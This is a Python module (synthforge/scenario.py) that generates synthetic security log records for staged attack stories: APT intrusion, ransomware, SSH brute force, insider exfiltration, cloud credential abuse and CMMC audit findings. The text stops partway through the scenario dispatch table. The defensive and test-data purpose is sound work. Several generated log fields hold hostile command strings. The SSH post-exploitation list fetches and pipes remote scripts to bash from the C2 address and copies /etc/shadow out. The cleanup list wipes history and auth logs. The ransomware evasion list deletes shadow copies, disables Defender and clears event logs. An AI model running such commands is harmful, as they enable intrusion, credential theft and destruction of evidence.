"""
synthforge/scenario.py
Behaviorally coherent scenario engine.
Each scenario generates records that share a single attacker IP, victim host,
username, malware family, and chronologically advancing timestamps — telling
one complete attack story rather than random unrelated events.
"""

import random
import string
import datetime

from synthforge.generators import (
    rand_ip, rand_ip, rand_hostname, rand_username, rand_name, rand_email,
    rand_hash, rand_domain, rand_url, rand_port, rand_guid, rand_cve,
    rand_ts_unix, DOMAINS, THREAT_ACTORS, MALWARE_FAMILIES, SNORT_MSGS,
    SNORT_CLASSES, NIST_CONTROLS, AWS_REGIONS, ORG_NAMES, SEVERITY_LEVELS,
)

# ─────────────────────────────────────────────────────────────────────────────
#  AVAILABLE SCENARIOS
# ─────────────────────────────────────────────────────────────────────────────

SCENARIOS = [
    "APT Intrusion Campaign",
    "Ransomware Outbreak",
    "Insider Threat – Data Exfiltration",
    "SSH Brute Force → Compromise",
    "Cloud Credential Abuse",
    "CMMC Audit Finding Chain",
]


# ─────────────────────────────────────────────────────────────────────────────
#  SHARED CONTEXT
# ─────────────────────────────────────────────────────────────────────────────

class CohesionContext:
    """
    Shared 'ground truth' state so all records in a scenario agree on the
    same actors, hosts, IPs, and a monotonically advancing clock.
    """

    def __init__(self, scenario: str) -> None:
        self.scenario      = scenario
        self.attacker_ip   = rand_ip()
        self.attacker_ip2  = rand_ip()
        self.victim_host   = rand_hostname("windows")
        self.victim_host2  = rand_hostname("windows")
        self.linux_host    = rand_hostname("linux")
        self.victim_ip     = rand_ip(private=True)
        self.victim_ip2    = rand_ip(private=True)
        self.dc_ip         = f"10.{random.randint(1,10)}.{random.randint(1,5)}.{random.choice([10,20,50,100])}"
        self.domain        = random.choice([d.split(".")[0].upper() for d in DOMAINS])
        self.user          = rand_username()
        self.user2         = rand_username()
        self.admin_user    = f"adm_{rand_username()}"
        self.malware       = random.choice(MALWARE_FAMILIES)
        self.actor         = random.choice(THREAT_ACTORS)
        self.c2_domain     = rand_domain()
        self.c2_ip         = rand_ip()
        self.payload_hash  = rand_hash("sha256")
        self.payload_name  = f"{random.choice(['svchost32','update','winlogon64','msiexec32','taskhost'])}.exe"
        self.staging_path  = f"C:\\Users\\{self.user}\\AppData\\Roaming\\{self.payload_name}"
        self.ps_cmd        = f"powershell.exe -nop -w hidden -enc {''.join(random.choices(string.ascii_letters+string.digits+'/+=',k=80))}"
        self.reg_key       = r"HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run"
        self.cve           = rand_cve()
        self.start_ts      = rand_ts_unix(days_back=30)
        self._tick         = 0

    def ts(self, extra_sec: int = None) -> str:
        """Return an ISO timestamp that advances chronologically."""
        self._tick += extra_sec if extra_sec is not None else random.randint(2, 300)
        return datetime.datetime.utcfromtimestamp(
            self.start_ts + self._tick).strftime("%Y-%m-%dT%H:%M:%S.%fZ")

    def ts_syslog(self, extra_sec: int = None) -> str:
        self._tick += extra_sec if extra_sec is not None else random.randint(2, 120)
        return datetime.datetime.utcfromtimestamp(
            self.start_ts + self._tick).strftime("%b %d %H:%M:%S")


# ─────────────────────────────────────────────────────────────────────────────
#  SCENARIO ENGINE
# ─────────────────────────────────────────────────────────────────────────────

class ScenarioEngine:
    """
    Generates coherent, story-driven record sequences.
    Each record includes _scenario_phase and _scenario_event metadata
    so analysts can see exactly where in the kill chain each record sits.
    """

    @staticmethod
    def _tag(record: dict, phase: str, desc: str) -> dict:
        record["_scenario_phase"] = phase
        record["_scenario_event"] = desc
        return record

    # ── APT INTRUSION CAMPAIGN ───────────────────────────────────────────────

    @staticmethod
    def apt_campaign(count: int, ctx: CohesionContext) -> list:
        phases = [
            ("1-Recon",         ScenarioEngine._apt_recon),
            ("2-InitialAccess", ScenarioEngine._apt_initial_access),
            ("3-Execution",     ScenarioEngine._apt_execution),
            ("4-Persistence",   ScenarioEngine._apt_persistence),
            ("5-LateralMove",   ScenarioEngine._apt_lateral),
            ("6-Collection",    ScenarioEngine._apt_collection),
            ("7-Exfiltration",  ScenarioEngine._apt_exfil),
        ]
        return ScenarioEngine._distribute(phases, count, ctx)

    @staticmethod
    def _apt_recon(ctx: CohesionContext, phase: str) -> dict:
        port = random.choice([22, 80, 135, 139, 443, 445, 3389, 5985, 8080])
        r = {
            "timestamp": ctx.ts(5),
            "sensor": "IDS-01",
            "action": "Alert",
            "classification": "network-scan",
            "priority": 2,
            "message": random.choice([
                "ET SCAN Nmap Scripting Engine User-Agent Detected",
                "ET SCAN Masscan User-Agent Detected",
                "ET SCAN Rapid UDP Port Scan",
                "ET HUNTING Suspicious Port Sweep Detected",
            ]),
            "protocol": "TCP",
            "src_ip": ctx.attacker_ip, "src_port": rand_port("ephemeral"),
            "dst_ip": ctx.victim_ip,   "dst_port": port,
            "sid": random.randint(2000000, 2999999), "rev": 1, "gid": 1,
            "rule_set": "emerging-threats",
        }
        return ScenarioEngine._tag(r, phase, f"Attacker {ctx.attacker_ip} scanning {ctx.victim_ip}:{port}")

    @staticmethod
    def _apt_initial_access(ctx: CohesionContext, phase: str) -> dict:
        r = {
            "timestamp": ctx.ts(600),
            "EventID": 4625,
            "Message": "An account failed to log on",
            "TimeCreated": ctx.ts(30),
            "Computer": f"{ctx.victim_host}.{random.choice(DOMAINS)}",
            "Channel": "Security", "Level": "Information",
            "UserName": ctx.user, "UserDomain": ctx.domain,
            "LogonType": 3, "LogonTypeName": "Network",
            "ProcessName": "C:\\Windows\\System32\\lsass.exe",
            "IPAddress": ctx.attacker_ip,
            "WorkstationName": rand_hostname("windows"),
            "AuthPackage": "NTLM",
            "FailureReason": "%%2313 - Unknown user name or bad password",
            "attempt_number": random.randint(5, 50),
        }
        return ScenarioEngine._tag(r, phase, f"Brute force on {ctx.user}@{ctx.victim_host} from {ctx.attacker_ip}")

    @staticmethod
    def _apt_execution(ctx: CohesionContext, phase: str) -> dict:
        r = {
            "EventID": 1,
            "EventName": "Process Creation",
            "UtcTime": ctx.ts(120),
            "Computer": ctx.victim_host,
            "RuleName": "technique_id=T1059.001,technique_name=PowerShell",
            "ProcessGuid": rand_guid(),
            "ProcessId": random.randint(4000, 9000),
            "Image": ctx.staging_path,
            "CommandLine": ctx.ps_cmd,
            "CurrentDirectory": "C:\\Users\\Public\\",
            "User": f"{ctx.domain}\\{ctx.user}",
            "IntegrityLevel": "High",
            "Hashes": f"MD5={rand_hash('md5')},SHA256={ctx.payload_hash},IMPHASH={rand_hash('md5')}",
            "ParentImage": "C:\\Windows\\System32\\cmd.exe",
            "DestinationIp": ctx.c2_ip,
            "DestinationPort": random.choice([443, 80, 8080, 8443]),
            "Protocol": "tcp",
        }
        return ScenarioEngine._tag(r, phase, f"Malware {ctx.payload_name} executed, C2 beacon to {ctx.c2_ip}")

    @staticmethod
    def _apt_persistence(ctx: CohesionContext, phase: str) -> dict:
        r = {
            "timestamp": ctx.ts(60),
            "computer": ctx.victim_host,
            "hive": "HKLM",
            "key_path": ctx.reg_key,
            "value_name": "WindowsUpdateService",
            "value_type": "REG_SZ",
            "value_data": ctx.staging_path,
            "action": "SetValue",
            "process": ctx.payload_name,
            "process_id": random.randint(4000, 9000),
            "TimeCreated": ctx.ts(5),
            "EventID": 13,
            "EventName": "RegistryValue",
        }
        return ScenarioEngine._tag(r, phase, f"Persistence via Run key -> {ctx.payload_name}")

    @staticmethod
    def _apt_lateral(ctx: CohesionContext, phase: str) -> dict:
        r = {
            "EventID": 4648,
            "Message": "A logon was attempted using explicit credentials",
            "TimeCreated": ctx.ts(300),
            "Computer": f"{ctx.victim_host2}.{random.choice(DOMAINS)}",
            "Channel": "Security", "Level": "Information",
            "UserName": ctx.admin_user, "UserDomain": ctx.domain,
            "LogonType": 3, "LogonTypeName": "Network",
            "ParentProcessName": ctx.staging_path,
            "IPAddress": ctx.victim_ip,
            "TargetServer": ctx.dc_ip,
            "TargetServerName": f"DC01.{ctx.domain}.LOCAL",
            "TargetUserName": ctx.admin_user,
            "AuthPackage": "Kerberos",
            "SubjectUserName": ctx.user,
            "WorkstationName": ctx.victim_host,
        }
        return ScenarioEngine._tag(r, phase, f"Lateral movement: {ctx.user} -> {ctx.admin_user} on DC {ctx.dc_ip}")

    @staticmethod
    def _apt_collection(ctx: CohesionContext, phase: str) -> dict:
        r = {
            "timestamp": ctx.ts(180),
            "computer": ctx.victim_host,
            "event_id": 4104,
            "script_block_id": rand_guid(),
            "script_block_text": f"Compress-Archive -Path C:\\Users\\{ctx.user}\\Documents -DestinationPath C:\\Temp\\archive_{rand_hash('md5')[:8]}.zip -Force",
            "user": f"{ctx.domain}\\{ctx.user}",
            "command_name": "Compress-Archive",
            "host_name": "ConsoleHost",
            "is_obfuscated": False, "encoded": False,
            "TimeCreated": ctx.ts(10),
        }
        return ScenarioEngine._tag(r, phase, "Data staged: user documents compressed to C:\\Temp\\")

    @staticmethod
    def _apt_exfil(ctx: CohesionContext, phase: str) -> dict:
        bytes_out = random.randint(5_000_000, 500_000_000)
        r = {
            "timestamp": ctx.ts(120),
            "sensor": "FW-EDGE-01",
            "action": "Alert",
            "classification": "trojan-activity",
            "priority": 1,
            "message": f"ET TROJAN {ctx.actor} C2 Exfiltration Detected",
            "protocol": "TCP",
            "src_ip": ctx.victim_ip, "src_port": rand_port("ephemeral"),
            "dst_ip": ctx.c2_ip,    "dst_port": 443,
            "sid": random.randint(2000000, 2999999), "rev": 4, "gid": 1,
            "rule_set": "emerging-threats",
            "bytes_out": bytes_out,
            "c2_domain": ctx.c2_domain,
        }
        return ScenarioEngine._tag(r, phase, f"Exfil {bytes_out//1024//1024} MB: {ctx.victim_ip} -> {ctx.c2_ip}:443 ({ctx.c2_domain})")

    # ── RANSOMWARE OUTBREAK ───────────────────────────────────────────────────

    @staticmethod
    def ransomware(count: int, ctx: CohesionContext) -> list:
        phases = [
            ("1-InitialAccess",  ScenarioEngine._ransom_access),
            ("2-Execution",      ScenarioEngine._ransom_exec),
            ("3-DefenseEvasion", ScenarioEngine._ransom_evasion),
            ("4-Impact",         ScenarioEngine._ransom_impact),
            ("5-Detection",      ScenarioEngine._ransom_detection),
        ]
        return ScenarioEngine._distribute(phases, count, ctx)

    @staticmethod
    def _ransom_access(ctx: CohesionContext, phase: str) -> dict:
        r = {
            "EventID": 4624, "Message": "An account was successfully logged on",
            "TimeCreated": ctx.ts(10),
            "Computer": f"{ctx.victim_host}.{random.choice(DOMAINS)}",
            "Channel": "Security", "Level": "Information",
            "UserName": ctx.user, "UserDomain": ctx.domain,
            "LogonType": 10, "LogonTypeName": "RemoteInteractive",
            "ProcessName": "C:\\Windows\\System32\\winlogon.exe",
            "IPAddress": ctx.attacker_ip,
            "WorkstationName": rand_hostname("windows"),
            "AuthPackage": "NTLM",
        }
        return ScenarioEngine._tag(r, phase, f"RDP logon from {ctx.attacker_ip} as {ctx.user}")

    @staticmethod
    def _ransom_exec(ctx: CohesionContext, phase: str) -> dict:
        r = {
            "timestamp": ctx.ts(30),
            "computer": ctx.victim_host,
            "alert_id": rand_guid(),
            "threat_name": f"Ransom:Win32/{ctx.malware}",
            "severity": "Severe", "category": "Ransomware",
            "action_taken": "Block", "detection_type": "BehaviorBased",
            "detection_source": "RealtimeProtection",
            "affected_file": ctx.staging_path,
            "file_hash": ctx.payload_hash,
            "process_name": ctx.payload_name,
            "process_id": random.randint(3000, 9000),
            "user": f"{ctx.domain}\\{ctx.user}",
        }
        return ScenarioEngine._tag(r, phase, f"Defender detected {ctx.malware} ransomware — {ctx.payload_name}")

    @staticmethod
    def _ransom_evasion(ctx: CohesionContext, phase: str) -> dict:
        scripts = [
            "netsh advfirewall set allprofiles state off",
            "Get-WmiObject Win32_ShadowCopy | ForEach-Object { $_.Delete() }",
            "wevtutil cl Security; wevtutil cl System; wevtutil cl Application",
            f"Add-MpPreference -ExclusionPath C:\\Users\\{ctx.user}\\AppData",
            "Set-MpPreference -DisableRealtimeMonitoring $true",
            "bcdedit /set {default} recoveryenabled No",
            "vssadmin delete shadows /all /quiet",
        ]
        r = {
            "timestamp": ctx.ts(20),
            "computer": ctx.victim_host,
            "event_id": 4104,
            "script_block_id": rand_guid(),
            "script_block_text": random.choice(scripts),
            "user": f"{ctx.domain}\\{ctx.user}",
            "command_name": "Set-MpPreference",
            "is_obfuscated": True, "encoded": True,
            "TimeCreated": ctx.ts(3),
        }
        return ScenarioEngine._tag(r, phase, "Defense evasion: AV disabled, shadow copies deleted, firewall off")

    @staticmethod
    def _ransom_impact(ctx: CohesionContext, phase: str) -> dict:
        exts     = [".docx",".xlsx",".pdf",".jpg",".db",".sql",".bak",".pst",".zip",".key"]
        enc_ext  = f".{ctx.malware.lower()[:6]}"
        n_files  = random.randint(500, 50000)
        obj_name = f"C:\\Users\\{ctx.user}\\Documents\\file{random.randint(1,999)}{random.choice(exts)}{enc_ext}"
        r = {
            "timestamp": ctx.ts(10),
            "EventID": 4663,
            "Message": "An attempt was made to access an object",
            "TimeCreated": ctx.ts(2),
            "Computer": ctx.victim_host,
            "Channel": "Security",
            "ObjectType": "File",
            "ObjectName": obj_name,
            "ProcessName": ctx.staging_path,
            "ProcessID": random.randint(3000, 9000),
            "UserName": ctx.user, "UserDomain": ctx.domain,
            "AccessMask": "0x40000000",
            "Accesses": "WriteData (or AddFile)",
            "files_encrypted_estimate": n_files,
            "ransom_note_dropped": f"C:\\Users\\{ctx.user}\\Desktop\\README-{ctx.malware.upper()}.txt",
        }
        return ScenarioEngine._tag(r, phase, f"File encryption in progress — {n_files:,} files affected")

    @staticmethod
    def _ransom_detection(ctx: CohesionContext, phase: str) -> dict:
        r = {
            "timestamp": ctx.ts(600),
            "sensor": "SIEM-01",
            "action": "Alert", "classification": "trojan-activity", "priority": 1,
            "message": f"ET TROJAN {ctx.malware} Ransomware Beacon",
            "protocol": "TCP",
            "src_ip": ctx.victim_ip, "src_port": rand_port("ephemeral"),
            "dst_ip": ctx.c2_ip,    "dst_port": 443,
            "sid": random.randint(2800000, 2999999), "rev": 3, "gid": 1,
            "rule_set": "emerging-threats",
            "correlated_hosts": [ctx.victim_host, ctx.victim_host2],
            "ioc_matched": ctx.payload_hash,
            "c2_domain": ctx.c2_domain,
        }
        return ScenarioEngine._tag(r, phase, f"SIEM: ransomware C2 beacon confirmed, 2 hosts impacted")

    # ── SSH BRUTE FORCE → COMPROMISE ─────────────────────────────────────────

    @staticmethod
    def ssh_bruteforce(count: int, ctx: CohesionContext) -> list:
        phases = [
            ("1-Scanning",    ScenarioEngine._ssh_scan),
            ("2-BruteForce",  ScenarioEngine._ssh_brute),
            ("3-Success",     ScenarioEngine._ssh_success),
            ("4-PostExploit", ScenarioEngine._ssh_postexploit),
            ("5-Cleanup",     ScenarioEngine._ssh_cleanup),
        ]
        return ScenarioEngine._distribute(phases, count, ctx)

    @staticmethod
    def _ssh_scan(ctx: CohesionContext, phase: str) -> dict:
        ts  = ctx.ts_syslog(10)
        msg = f"kernel: TCP: possible SYN flooding on port 22. Sending cookies. Check SNMP counters."
        r = {
            "timestamp": ts, "hostname": ctx.linux_host, "facility": "kern",
            "program": "kernel", "message": msg,
            "src_ip": ctx.attacker_ip,
            "raw": f"{ts} {ctx.linux_host} {msg}",
        }
        return ScenarioEngine._tag(r, phase, f"Port scan on port 22 from {ctx.attacker_ip}")

    @staticmethod
    def _ssh_brute(ctx: CohesionContext, phase: str) -> dict:
        ts   = ctx.ts_syslog(5)
        user = random.choice([ctx.user, "root", "admin", "ubuntu", rand_username()])
        pid  = random.randint(1000, 65535)
        msg  = f"sshd[{pid}]: Failed password for {'invalid user ' if random.random()>.5 else ''}{user} from {ctx.attacker_ip} port {rand_port('ephemeral')} ssh2"
        r = {
            "timestamp": ts, "hostname": ctx.linux_host,
            "facility": "auth", "program": "sshd", "pid": pid,
            "message": msg, "user": user, "src_ip": ctx.attacker_ip,
            "attempt_count": random.randint(1, 500),
            "raw": f"{ts} {ctx.linux_host} {msg}",
        }
        return ScenarioEngine._tag(r, phase, f"Brute force attempt #{r['attempt_count']} on {user}@{ctx.linux_host}")

    @staticmethod
    def _ssh_success(ctx: CohesionContext, phase: str) -> dict:
        ts  = ctx.ts_syslog(2)
        pid = random.randint(1000, 65535)
        msg = f"sshd[{pid}]: Accepted password for {ctx.user} from {ctx.attacker_ip} port {rand_port('ephemeral')} ssh2"
        r = {
            "timestamp": ts, "hostname": ctx.linux_host,
            "facility": "auth", "program": "sshd", "pid": pid,
            "message": msg, "user": ctx.user, "src_ip": ctx.attacker_ip,
            "auth_method": "password", "session_opened": True,
            "raw": f"{ts} {ctx.linux_host} {msg}",
        }
        return ScenarioEngine._tag(r, phase, f"SSH SUCCESS — {ctx.user} authenticated from {ctx.attacker_ip}")

    @staticmethod
    def _ssh_postexploit(ctx: CohesionContext, phase: str) -> dict:
        cmds = [
            f"wget -q http://{ctx.c2_ip}/implant.sh -O /tmp/.{rand_hash('md5')[:6]}.sh && chmod +x /tmp/.{rand_hash('md5')[:6]}.sh",
            "sudo -l",
            "cat /etc/passwd | grep -v nologin",
            f"curl -s http://{ctx.c2_ip}/stage2 | bash",
            "id; whoami; hostname; uname -a",
            "find / -perm -4000 -type f 2>/dev/null",
            f"scp /etc/shadow {ctx.user}@{ctx.c2_ip}:/tmp/",
            "python3 -c 'import pty; pty.spawn(\"/bin/bash\")'",
        ]
        r = {
            "line_number": random.randint(1, 100),
            "timestamp_readable": ctx.ts(10),
            "user": ctx.user,
            "command": random.choice(cmds),
            "shell": "/bin/bash",
            "session_id": random.randint(1, 50),
            "tty": "pts/0",
            "hostname": ctx.linux_host,
            "src_ip": ctx.attacker_ip,
        }
        return ScenarioEngine._tag(r, phase, f"Post-exploitation command on {ctx.linux_host} as {ctx.user}")

    @staticmethod
    def _ssh_cleanup(ctx: CohesionContext, phase: str) -> dict:
        ts   = ctx.ts_syslog(120)
        cmds = [
            f"history -c && rm -rf ~/.bash_history /tmp/.* /var/log/auth.log",
            f"sed -i '/{ctx.attacker_ip}/d' /var/log/auth.log",
            "find /tmp -mmin -60 -type f -delete",
            f"unset HISTFILE; kill -9 $PPID",
        ]
        pid = random.randint(1000, 65535)
        msg = f"bash[{pid}]: AUDIT: user {ctx.user} ran: {random.choice(cmds)}"
        r = {
            "timestamp": ts, "hostname": ctx.linux_host,
            "facility": "auth", "program": "bash", "pid": pid,
            "message": msg, "user": ctx.user,
            "raw": f"{ts} {ctx.linux_host} {msg}",
        }
        return ScenarioEngine._tag(r, phase, "Anti-forensics: log tampering and cleanup activity detected")

    # ── INSIDER THREAT – DATA EXFILTRATION ───────────────────────────────────

    @staticmethod
    def insider_threat(count: int, ctx: CohesionContext) -> list:
        phases = [
            ("1-Enumeration", ScenarioEngine._insider_enum),
            ("2-Access",      ScenarioEngine._insider_access),
            ("3-Staging",     ScenarioEngine._insider_staging),
            ("4-Exfil",       ScenarioEngine._insider_exfil),
            ("5-Indicator",   ScenarioEngine._insider_indicator),
        ]
        return ScenarioEngine._distribute(phases, count, ctx)

    @staticmethod
    def _insider_enum(ctx: CohesionContext, phase: str) -> dict:
        r = {
            "EventID": 4798,
            "Message": "A user's local group membership was enumerated",
            "TimeCreated": ctx.ts(30),
            "Computer": f"{ctx.victim_host}.{random.choice(DOMAINS)}",
            "Channel": "Security", "Level": "Information",
            "UserName": ctx.user, "UserDomain": ctx.domain,
            "LogonType": 2, "LogonTypeName": "Interactive",
            "ProcessName": "C:\\Windows\\System32\\cmd.exe",
            "IPAddress": ctx.victim_ip,
            "TargetUserName": ctx.admin_user,
            "SubjectUserName": ctx.user,
            "WorkstationName": ctx.victim_host,
        }
        return ScenarioEngine._tag(r, phase, f"Insider {ctx.user} enumerating group memberships")

    @staticmethod
    def _insider_access(ctx: CohesionContext, phase: str) -> dict:
        share = random.choice(["\\\\*\\HR_Files","\\\\*\\Finance","\\\\*\\Contracts","\\\\*\\CUI_Data","\\\\*\\IPR_Vault"])
        r = {
            "EventID": 5140,
            "Message": "A network share object was accessed",
            "TimeCreated": ctx.ts(60),
            "Computer": ctx.dc_ip,
            "Channel": "Security", "Level": "Information",
            "UserName": ctx.user, "UserDomain": ctx.domain,
            "LogonType": 3, "LogonTypeName": "Network",
            "ShareName": share,
            "ShareLocalPath": random.choice(["C:\\Shares\\HR","D:\\Finance","E:\\Contracts","F:\\CUI"]),
            "AccessMask": "0x1", "Accesses": "ReadData (or ListDirectory)",
            "IPAddress": ctx.victim_ip,
            "WorkstationName": ctx.victim_host,
        }
        return ScenarioEngine._tag(r, phase, f"Insider accessed sensitive share {share}")

    @staticmethod
    def _insider_staging(ctx: CohesionContext, phase: str) -> dict:
        n_files  = random.randint(100, 5000)
        size_mb  = random.randint(50, 5000)
        r = {
            "timestamp": ctx.ts(300),
            "computer": ctx.victim_host,
            "event_id": 4104,
            "script_block_id": rand_guid(),
            "script_block_text": f"robocopy \\\\{ctx.dc_ip}\\CUI_Data C:\\Users\\{ctx.user}\\AppData\\Local\\Temp\\backup /MIR /Z /LOG:NUL",
            "user": f"{ctx.domain}\\{ctx.user}",
            "command_name": "Invoke-Command",
            "host_name": "ConsoleHost",
            "is_obfuscated": False, "encoded": False,
            "TimeCreated": ctx.ts(5),
            "estimated_files": n_files,
            "estimated_size_mb": size_mb,
        }
        return ScenarioEngine._tag(r, phase, f"Data staging: {size_mb} MB copied to local temp folder")

    @staticmethod
    def _insider_exfil(ctx: CohesionContext, phase: str) -> dict:
        size_bytes = random.randint(50_000_000, 2_000_000_000)
        dest       = random.choice(["dropbox.com","drive.google.com","wetransfer.com","mega.nz","onedrive.live.com"])
        r = {
            "timestamp": ctx.ts(600),
            "client_ip": ctx.victim_ip,
            "result_code": "TCP_MISS/200",
            "bytes": size_bytes,
            "method": "POST",
            "url": f"https://{dest}/upload",
            "user": ctx.user,
            "content_type": "application/octet-stream",
            "upload_destination": "Personal cloud storage",
            "anomaly_score": round(random.uniform(80, 100), 1),
        }
        return ScenarioEngine._tag(r, phase, f"Large upload {size_bytes//1024//1024} MB to {dest} — DLP trigger")

    @staticmethod
    def _insider_indicator(ctx: CohesionContext, phase: str) -> dict:
        r = {
            "finding_id": f"VLN-{random.randint(10000,99999)}",
            "severity": "High",
            "description": f"Insider threat indicators: user {ctx.user} accessed sensitive shares, staged files, and uploaded data to personal cloud storage.",
            "user_account": ctx.user, "user_domain": ctx.domain,
            "anomaly_score": round(random.uniform(85.0, 99.9), 1),
            "correlated_events": random.randint(15, 200),
            "detection_date": ctx.ts(60),
            "status": "Open",
            "nist_controls": ["AC-2","AC-3","AU-6","SI-4"],
        }
        return ScenarioEngine._tag(r, phase, f"DLP/UEBA alert: insider threat score {r['anomaly_score']} — escalate to CISO")

    # ── CLOUD CREDENTIAL ABUSE ────────────────────────────────────────────────

    @staticmethod
    def cloud_cred_abuse(count: int, ctx: CohesionContext) -> list:
        phases = [
            ("1-CredTheft",   ScenarioEngine._cloud_theft),
            ("2-Recon",       ScenarioEngine._cloud_recon),
            ("3-Privilege",   ScenarioEngine._cloud_priv),
            ("4-Persistence", ScenarioEngine._cloud_persist),
            ("5-Detection",   ScenarioEngine._cloud_detect),
        ]
        return ScenarioEngine._distribute(phases, count, ctx)

    @staticmethod
    def _cloud_theft(ctx: CohesionContext, phase: str) -> dict:
        r = {
            "secret_id": f"SEC-{random.randint(10000,99999)}",
            "secret_type": "AWS_ACCESS_KEY",
            "secret_value": f"AKIA{''.join(random.choices(string.ascii_uppercase+string.digits,k=16))}",
            "entropy": 5.8,
            "file_path": ".env",
            "repo": f"{ctx.user}/backend-service",
            "commit_sha": rand_hash("sha1")[:40],
            "author": rand_name(),
            "author_email": rand_email(),
            "committed_at": ctx.ts(10),
            "is_valid": True,
            "risk_level": "Critical",
            "scanner": "Gitleaks",
            "remediation": "Revoke and rotate",
        }
        return ScenarioEngine._tag(r, phase, f"AWS key exposed in public GitHub repo")

    @staticmethod
    def _cloud_recon(ctx: CohesionContext, phase: str) -> dict:
        r = {
            "eventTime": ctx.ts(1800),
            "eventVersion": "1.08",
            "eventSource": "iam.amazonaws.com",
            "eventName": "GetAccountAuthorizationDetails",
            "awsRegion": random.choice(AWS_REGIONS),
            "sourceIPAddress": ctx.attacker_ip,
            "userAgent": "aws-cli/2.13",
            "userIdentity": {
                "type": "IAMUser",
                "principalId": f"AIDA{''.join(random.choices(string.ascii_uppercase+string.digits,k=16))}",
                "arn": f"arn:aws:iam::{random.randint(100000000000,999999999999)}:user/{ctx.user}",
                "accountId": str(random.randint(100000000000,999999999999)),
                "userName": ctx.user,
            },
            "requestParameters": {},
            "requestID": rand_guid(), "eventID": rand_guid(),
            "readOnly": True, "errorCode": "",
            "anomaly": "Unusual IP — no prior access from this geolocation",
            "geo_country": random.choice(["Russia","China","Iran","North Korea"]),
        }
        return ScenarioEngine._tag(r, phase, f"AWS IAM enumeration from {ctx.attacker_ip} using stolen key")

    @staticmethod
    def _cloud_priv(ctx: CohesionContext, phase: str) -> dict:
        r = {
            "eventTime": ctx.ts(300),
            "eventVersion": "1.08",
            "eventSource": "iam.amazonaws.com",
            "eventName": "AttachUserPolicy",
            "awsRegion": "us-east-1",
            "sourceIPAddress": ctx.attacker_ip,
            "userAgent": "aws-cli/2.13",
            "userIdentity": {
                "type": "IAMUser",
                "arn": f"arn:aws:iam::{random.randint(100000000000,999999999999)}:user/{ctx.user}",
                "accountId": str(random.randint(100000000000,999999999999)),
                "userName": ctx.user,
                "principalId": f"AIDA{''.join(random.choices(string.ascii_uppercase+string.digits,k=16))}",
            },
            "requestParameters": {
                "userName": ctx.user,
                "policyArn": "arn:aws:iam::aws:policy/AdministratorAccess",
            },
            "requestID": rand_guid(), "eventID": rand_guid(),
            "readOnly": False, "errorCode": "",
        }
        return ScenarioEngine._tag(r, phase, f"PRIVILEGE ESCALATION: AdministratorAccess attached to {ctx.user}")

    @staticmethod
    def _cloud_persist(ctx: CohesionContext, phase: str) -> dict:
        r = {
            "eventTime": ctx.ts(120),
            "eventSource": "iam.amazonaws.com",
            "eventName": "CreateAccessKey",
            "awsRegion": "us-east-1",
            "sourceIPAddress": ctx.attacker_ip,
            "userAgent": "aws-cli/2.13",
            "userIdentity": {
                "type": "IAMUser",
                "userName": ctx.user,
                "arn": f"arn:aws:iam::{random.randint(100000000000,999999999999)}:user/{ctx.user}",
                "accountId": str(random.randint(100000000000,999999999999)),
                "principalId": f"AIDA{''.join(random.choices(string.ascii_uppercase+string.digits,k=16))}",
            },
            "requestParameters": {"userName": ctx.admin_user},
            "new_access_key": f"AKIA{''.join(random.choices(string.ascii_uppercase+string.digits,k=16))}",
            "requestID": rand_guid(), "eventID": rand_guid(),
            "readOnly": False, "errorCode": "",
        }
        return ScenarioEngine._tag(r, phase, f"Backdoor key created for {ctx.admin_user}")

    @staticmethod
    def _cloud_detect(ctx: CohesionContext, phase: str) -> dict:
        n_calls = random.randint(20, 500)
        r = {
            "eventTime": ctx.ts(600),
            "eventSource": "guardduty.amazonaws.com",
            "eventName": "GenerateFinding",
            "finding_type": "UnauthorizedAccess:IAMUser/InstanceCredentialExfiltration.OutsideAWS",
            "finding_id": rand_guid(),
            "severity": 8.5,
            "description": f"AWS credentials for IAMUser/{ctx.user} are being used from external IP {ctx.attacker_ip}.",
            "account_id": str(random.randint(100000000000,999999999999)),
            "region": "us-east-1",
            "actor_ip": ctx.attacker_ip,
            "actor_country": random.choice(["Russia","China","Iran"]),
            "iam_user": ctx.user,
            "api_calls_made": n_calls,
        }
        return ScenarioEngine._tag(r, phase, f"GuardDuty: credential exfiltration — {n_calls} API calls from {ctx.attacker_ip}")

    # ── CMMC AUDIT FINDING CHAIN ─────────────────────────────────────────────

    @staticmethod
    def cmmc_audit(count: int, ctx: CohesionContext) -> list:
        controls = random.sample(NIST_CONTROLS, min(count, len(NIST_CONTROLS)))
        statuses = [
            "Not Implemented","Not Implemented","Partially Implemented",
            "Partially Implemented","Partially Implemented","Implemented",
            "Planned","Not Applicable",
        ]
        records = []
        for i in range(count):
            ctrl   = controls[i % len(controls)]
            status = random.choice(statuses)
            sev    = random.choice(["Critical","High","Medium","Low"])
            r = {
                "finding_id": f"CMMC-{random.randint(1000,9999)}",
                "control_id": ctrl,
                "control_family": ctrl.split("-")[0],
                "implementation_status": status,
                "severity": sev,
                "responsible_role": random.choice(["ISSO","ISSM","System Owner","CISO"]),
                "gap_description": f"Gap in {ctrl}: {random.choice(['MFA not enforced on all accounts','Audit logging not covering required events','Configuration baseline not documented','Incident response plan not tested in 12 months','Privileged access review overdue','Encryption not implemented for data at rest','Continuous monitoring not configured'])}",
                "asset_hostname": ctx.victim_host,
                "asset_ip": ctx.victim_ip,
                "assessment_date": ctx.ts(3600),
                "cmmc_level": random.choice(["Level 2","Level 3"]),
                "assessment_method": random.choice(["Examine","Test","Interview","Examine/Test"]),
                "assessor": rand_name(),
                "poam_required": status not in ("Implemented","Not Applicable"),
                "days_to_remediate": random.randint(30, 365) if status != "Implemented" else 0,
                "nist_controls": [ctrl],
            }
            records.append(ScenarioEngine._tag(r, f"CMMC-Finding-{sev}", f"Control {ctrl} — {status}"))
        return records

    # ── HELPERS ───────────────────────────────────────────────────────────────

    @staticmethod
    def _distribute(phases: list, count: int, ctx: CohesionContext) -> list:
        """Distribute `count` records across phases as evenly as possible."""
        records  = []
        per      = max(1, count // len(phases))
        remainder = count - per * len(phases)
        for i, (phase, fn) in enumerate(phases):
            n = per + (1 if i < remainder else 0)
            for _ in range(n):
                records.append(fn(ctx, phase))
        return records


# ─────────────────────────────────────────────────────────────────────────────
#  SCENARIO DISPATCHER
# ─────────────────────────────────────────────────────────────────────────────

SCENARIO_DISPATCH = {
    "APT Intrusion Campaign":             ScenarioEngine.apt_campaign,
    "Ransomware Outbreak":                ScenarioEngine.ransomware,
    "Insider Threat – Data Exfiltration": ScenarioEngine.insider_threat,
